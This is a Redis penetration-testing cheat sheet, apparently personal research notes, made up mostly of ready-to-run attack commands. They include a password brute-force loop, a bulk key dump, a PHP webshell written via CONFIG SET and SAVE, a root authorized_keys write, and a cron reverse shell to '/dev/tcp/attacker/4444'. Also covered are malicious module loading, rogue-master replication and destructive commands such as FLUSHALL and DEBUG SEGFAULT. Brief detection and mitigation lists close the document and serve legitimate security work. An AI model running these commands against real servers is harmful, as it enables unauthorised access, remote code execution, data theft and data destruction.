# Redis Attacks

## Overview

Redis is a fast in-memory key-value store often deployed without authentication on internal networks. When reachable, it offers escalation paths from arbitrary key R/W to RCE through abuse of legitimate Redis features.

## Quick Triage

```bash
# Reachable & version
redis-cli -h <target> -p 6379 PING       # +PONG
redis-cli -h <target> -p 6379 INFO server | grep -E "redis_version|os|process_id"

# Auth required?
redis-cli -h <target> -p 6379 INFO       # NOAUTH = locked, anything else = open

# What's protected mode?
redis-cli -h <target> -p 6379 CONFIG GET protected-mode

# Replication topology
redis-cli -h <target> INFO replication

# What dangerous commands are exposed?
redis-cli -h <target> CONFIG GET "rename-command-*"   # may not show
```

## Authentication Bypasses

### Default / Missing Auth

Pre-Redis 6, ACLs didn't exist; `requirepass` was the only barrier. ~30%+ of internet-exposed Redis instances historically had no password. On internal networks the rate is higher.

```bash
redis-cli -h target INFO server   # if this works, you're in
```

### Weak Password (`requirepass`)

```bash
# Crack with hydra (no native module, use redis-cli loop or hashcat)
for p in $(cat /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt); do
  resp=$(redis-cli -h target -a "$p" --no-auth-warning PING 2>/dev/null)
  [ "$resp" = "PONG" ] && { echo "FOUND: $p"; break; }
done
```

### ACL Misconfiguration (Redis 6+)

```bash
redis-cli -h target ACL LIST
redis-cli -h target ACL WHOAMI
redis-cli -h target ACL GETUSER default

# Default user often has '~*' (all keys) and '+@all' (all commands)
# That's an open invitation
```

## Reconnaissance via Open Redis

```bash
redis-cli -h target INFO              # all sections — versions, clients, memory, CPU
redis-cli -h target CLIENT LIST       # other connected clients (lateral movement targets)
redis-cli -h target CONFIG GET *      # full config
redis-cli -h target DBSIZE
redis-cli -h target KEYS '*'          # ⚠ blocks — use SCAN instead in prod
redis-cli -h target --scan --pattern '*'
```

Sensitive items often found in keys:
- Session tokens (`session:*`, `auth:*`)
- Cached SQL results / user records
- API keys in cache layer
- Job payloads with credentials (Sidekiq, RQ, Celery)

```bash
# Dump everything quickly
redis-cli -h target --scan | head -50 | while read k; do
  echo "=== $k ==="
  redis-cli -h target GET "$k" 2>/dev/null || redis-cli -h target HGETALL "$k"
done
```

## Persistence-Based RCE (Classic)

### CONFIG SET → SAVE → arbitrary file write

When `CONFIG SET dir` and `dbfilename` are unrestricted:

```bash
# Webshell via dbfilename
redis-cli -h target FLUSHALL
redis-cli -h target SET shell '<?php system($_GET["c"]); ?>'
redis-cli -h target CONFIG SET dir /var/www/html
redis-cli -h target CONFIG SET dbfilename shell.php
redis-cli -h target SAVE
# Now hit: http://target/shell.php?c=id
```

### SSH key write

```bash
( echo -e "\n\n"; cat ~/.ssh/id_rsa.pub; echo -e "\n\n" ) > /tmp/key.txt
redis-cli -h target -x SET sshkey < /tmp/key.txt
redis-cli -h target CONFIG SET dir /root/.ssh
redis-cli -h target CONFIG SET dbfilename authorized_keys
redis-cli -h target SAVE
# ssh root@target with your key
```

### Cron job write

```bash
redis-cli -h target FLUSHALL
redis-cli -h target SET payload "\n\n* * * * * bash -i >& /dev/tcp/attacker/4444 0>&1\n\n"
redis-cli -h target CONFIG SET dir /var/spool/cron/
redis-cli -h target CONFIG SET dbfilename root
redis-cli -h target SAVE
```

Modern hardening notes:
- Redis 7+ blocks `CONFIG SET dir` to certain dirs in protected mode
- `enable-protected-configs no` is required to even allow `CONFIG SET` for some configs
- These attacks work best on older versions, ACL-disabled, or `--protected-mode no`

## Lua Scripting (EVAL) Sandbox Escape

Older Redis (≤5.0.x) had Lua sandbox issues; modern versions are hardened. Still useful for:

```bash
# Confirm Lua is available
redis-cli -h target EVAL "return 'pong'" 0

# Read OS info via Lua (sandboxed in modern Redis)
redis-cli -h target EVAL "return redis.call('CONFIG','GET','dir')" 0
```

## Module Loading (RCE in Redis ≤7.4 with default config)

`MODULE LOAD` can load attacker-controlled `.so` for direct RCE.

```bash
# 1. Compile a malicious module (https://github.com/n0b0dyCN/redis-rogue-server)
# 2. Upload .so to target via SET + SAVE write primitive above
# 3. MODULE LOAD /tmp/exp.so
# 4. Module registers a custom command that shells out
redis-cli -h target MODULE LOAD /tmp/exp.so
redis-cli -h target system.exec "id"
```

In Redis 7.x: `enable-module-command no` is a default. Older versions: wide open.

## Replication Abuse — Rogue Master

This is the technique used in the user's own ongoing research (Redis 7.4.8 round 1-7).

```
Attacker stands up a fake Redis "master" → tells victim to REPLICAOF attacker
→ attacker pushes RDB payload → victim parses it → DoS or data injection
```

```bash
# 1. Run a fake master (Python, Go, or actual redis-server)
#    Have it serve a crafted RDB file when the slave asks for SYNC

# 2. Force the victim to slave to it
redis-cli -h victim REPLICAOF attacker.ip 6379
# (or SLAVEOF in older versions)

# 3. Watch the victim crash, persist garbage, or accept your keys
```

Validation goals (research-grade):
- Crash on malformed RDB (DoS)
- Inject keys that bypass ACL
- File write via dbfilename mid-replication
- Module side-load on resync

See `Lab Targets/redis-8250-findings.md` for the documented research workflow.

## Useful Redis Commands Reference

| Command | Use |
|---|---|
| `INFO` | full server state |
| `CONFIG GET *` | full config (find dir, dbfilename, requirepass) |
| `CONFIG REWRITE` | flush in-memory config to disk |
| `CLIENT LIST` | other connected clients |
| `CLIENT KILL` | disconnect them |
| `KEYS *` / `SCAN 0` | enumerate keys (SCAN is non-blocking) |
| `DEBUG SLEEP 30` | DoS via blocking command |
| `DEBUG SEGFAULT` | crash the server (if DEBUG enabled) |
| `FLUSHALL` | wipe all data — destructive, only with explicit auth |
| `SHUTDOWN NOSAVE` | stop the server — destructive |
| `MONITOR` | live stream of all commands (useful for sniffing other clients) |

## Detection Checklist

- [ ] `INFO server` succeeds without auth → critical
- [ ] `INFO server` succeeds with `default` ACL user, no password → critical
- [ ] `CONFIG GET dir` works → write-primitive enabled
- [ ] `MODULE LIST` works → RCE primitive enabled
- [ ] `DEBUG` commands enabled → DoS primitive
- [ ] `MONITOR` works → cross-tenant data leak
- [ ] Bind on `0.0.0.0` while reachable from untrusted networks
- [ ] `protected-mode no`
- [ ] No `rename-command` for dangerous commands

## Mitigations (for blue-side writeups)

- Bind to localhost or private interface only (`bind 127.0.0.1 -::1`)
- Set `requirepass` AND use ACL with restricted command sets
- `protected-mode yes`
- `rename-command CONFIG ""`, `MODULE ""`, `DEBUG ""`, `FLUSHALL ""`
- `enable-module-command no`, `enable-protected-configs no`
- TLS for replication
- Network ACLs even on internal segments

## References

- Redis Security: https://redis.io/docs/management/security/
- Redis ACL: https://redis.io/docs/management/security/acl/
- redis-rogue-server PoC: https://github.com/n0b0dyCN/redis-rogue-server
- HackTricks 6379 Redis: https://book.hacktricks.xyz/network-services-pentesting/6379-pentesting-redis
